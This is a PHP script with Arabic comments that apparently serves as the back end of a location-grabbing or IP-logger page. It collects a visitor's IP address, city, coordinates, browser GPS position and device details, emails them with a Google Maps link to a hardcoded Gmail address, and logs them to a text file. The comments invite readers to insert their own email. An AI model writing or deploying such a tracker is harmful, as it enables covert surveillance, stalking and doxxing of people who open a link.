<?php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // كل البيانات اللي جاية
    $ip = $_POST['ip'] ?? 'غير معروف';
    $country = $_POST['country'] ?? 'غير معروف';
    $city = $_POST['city'] ?? 'غير معروف';
    $region = $_POST['region'] ?? 'غير معروف';
    $lat = $_POST['lat'] ?? 'غير معروف';
    $lng = $_POST['lng'] ?? 'غير معروف';
    $gps_lat = $_POST['gps_lat'] ?? 'غير متاح';
    $gps_lng = $_POST['gps_lng'] ?? 'غير متاح';
    $user_agent = $_POST['user_agent'] ?? 'غير معروف';
    $language = $_POST['language'] ?? 'غير معروف';
    $platform = $_POST['platform'] ?? 'غير معروف';
    $screen = $_POST['screen'] ?? 'غير معروف';
    
    $timestamp = date('Y-m-d H:i:s');
    $remote_addr = $_SERVER['REMOTE_ADDR'] ?? 'غير معروف';
    
    // رسالة الإيميل المتكاملة
    $subject = "📍 موقع جديد: $city - $country | IP: $ip";
    $message = "
🚩 الموقع الجغرافي:
━━━━━━━━━━━━━━━━━━━━
IP: $ip
Real IP: $remote_addr
البلد: $country
المدينة: $city
المنطقة: $region
خط العرض: $lat
خط الطول: $lng
GPS (متصفح): $gps_lat, $gps_lng

📱 معلومات الجهاز:
━━━━━━━━━━━━━━━━━━━━
المتصفح: $user_agent
اللغة: $language
النظام: $platform
الشاشة: $screen

⏰ الوقت: $timestamp
━━━━━━━━━━━━━━━━━━━━━
للخريطة: https://www.google.com/maps?q=$lat,$lng
    ";
    
    // ضع إيميلك هنا 👇
    $to = "abdozidan2310@gmail.com"; // غيرها بإيميلك
    
    $headers = "From: no-reply@yourdomain.com\r\n";
    $headers .= "Content-type: text/plain; charset=UTF-8\r\n";
    $headers .= "MIME-Version: 1.0\r\n";
    
    mail($to, $subject, $message, $headers);
    
    // حفظ في ملف
    $log = "[$timestamp] $ip | $country | $city ($lat,$lng) | $user_agent\n";
    file_put_contents('locations.txt', $log, FILE_APPEND | LOCK_EX);
    
    echo 'success';
} else {
    echo 'error';
}
?>